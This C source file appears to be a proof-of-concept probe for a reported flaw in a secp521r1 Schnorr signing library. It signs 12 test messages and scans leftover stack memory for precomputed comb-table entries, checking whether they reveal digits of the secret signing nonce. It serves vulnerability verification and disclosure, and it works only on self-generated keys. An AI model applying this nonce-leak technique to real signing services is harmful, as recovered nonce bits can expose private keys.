/* Signing-path probe for FND-108611, rbitcoin-org/libsecp521r1 5576d1da62415864b2046e0e208ad63f89d95258.
 * Build as comb_residue_poc.c, with -O3 -flto. For 12 key/message pairs it recomputes the signing nonce with the
 * library's own functions, signs, and searches the dead stack for a comb table entry; it prints the entry found and
 * the entry the last comb step of the nonce multiplication is expected to select. */
#include "secp521r1.c"
#include <stdio.h>
#define DEPTH (192 * 1024)
static unsigned char g_copy[DEPTH];
static void opaque(void *p) { __asm__ __volatile__("" : : "r"(p) : "memory"); }
__attribute__((noinline)) static void poison(void) { volatile unsigned char buf[DEPTH]; size_t i; for (i = 0; i < DEPTH; i++) buf[i] = 0xA5; opaque((void *)buf); }
__attribute__((noinline)) static void capture(void) { unsigned char buf[DEPTH]; opaque(buf); memcpy(g_copy, buf, DEPTH); opaque(g_copy); }
static int expected_last_index(const secp521r1_context *ctx, const p521_scalar *gn) {
    p521_scalar d; uint32_t recoded[(COMB_BITS + 31) >> 5]; int i; uint32_t bits = 0, sign, tooth, bit_pos;
    memset(recoded, 0, sizeof(recoded)); p521_scalar_add(&d, &ctx->ecmult_gen_ctx.scalar_offset, gn);
    for (i = 0; i < 2 * P521_SC_WORDS && i < ((COMB_BITS + 31) >> 5); ++i) recoded[i] = p521_scalar_get_bits_limb32(&d, (unsigned int)(32 * i), 32);
    bit_pos = (COMB_BLOCKS - 1) * COMB_TEETH * COMB_SPACING;
    for (tooth = 0; tooth < COMB_TEETH; ++tooth) { bits ^= ((recoded[bit_pos >> 5] >> (bit_pos & 31)) & 1U) << tooth; bit_pos += COMB_SPACING; }
    sign = (bits >> (COMB_TEETH - 1)) & 1; return (int)((bits ^ ((uint32_t)0 - sign)) & (COMB_POINTS - 1)); }
int main(void) {
    secp521r1_context *ctx = secp521r1_context_create(SECP521R1_CONTEXT_NONE);
    static unsigned char sk66[66], msg[32], aux[32], sig[132]; static secp521r1_keypair kp; static secp521r1_pubkey pub; static p521_scalar sk, k; int i, r, mi, hits = 0, match = 0, any = 0;
    for (mi = 0; mi < 12; mi++) {
        int bl, ix, e_k, e_sk, found = 0, fb = -1, fi = -1; size_t off;
        for (i = 0; i < 66; i++) sk66[i] = (unsigned char)(0x11 + 3 * i + 7 * mi * (i + 1)); sk66[0] = 0;
        for (i = 0; i < 32; i++) { msg[i] = (unsigned char)(i + 31 * mi); aux[i] = (unsigned char)(0xC0 + i + mi); }
        if (!secp521r1_keypair_create(ctx, &kp, sk66) || !secp521r1_keypair_pub(ctx, &pub, &kp)) return 2;
        p521_scalar_set_b66(&sk, sk66, NULL);
        { unsigned char masked[66], pk_enc[66], nb[66]; p521_ge P; p521_shake256 st; secp521r1_pubkey_load(ctx, &P, &pub); p521_eckey_pubkey_serialize_packed(&P, pk_enc); p521_schnorr_mask_secret(masked, &sk, aux);
          p521_shake256_v4_init(&st, "schnorr/nonce", 13, 66); p521_shake256_v4_write_frame(&st, masked, 66); p521_shake256_v4_write_frame(&st, pk_enc, 66); p521_shake256_v4_write_frame(&st, msg, 32); p521_shake256_v4_finish(&st, nb, 66); p521_scalar_set_b66_wide(&k, nb); }
        e_k = expected_last_index(ctx, &k); e_sk = expected_last_index(ctx, &sk);
        poison(); r = secp521r1_schnorrsig_sign(ctx, sig, msg, 32, &kp, aux); capture();
        for (bl = 0; bl < COMB_BLOCKS; bl++) for (ix = 0; ix < COMB_POINTS; ix++) { const unsigned char *p = (const unsigned char *)&p521_ecmult_gen_prec_table[bl][ix] + 16;
            for (off = 0; off + 16 <= DEPTH; off++) if (memcmp(g_copy + off, p, 16) == 0) { found++; fb = bl; fi = ix; break; } }
        printf("msg %2d sign ret=%d entries=%d block=%d index=%d  expected nonce digit=%d (key digit=%d)%s\n", mi, r, found, fb, fi, e_k, e_sk, found && fi == e_k ? "  MATCH-NONCE" : "");
        hits += found; any += found > 0; match += (found && fi == e_k);
    }
    printf("signatures with a table entry left: %d of 12; equal to the nonce digit: %d\n", any, match); return 0; }
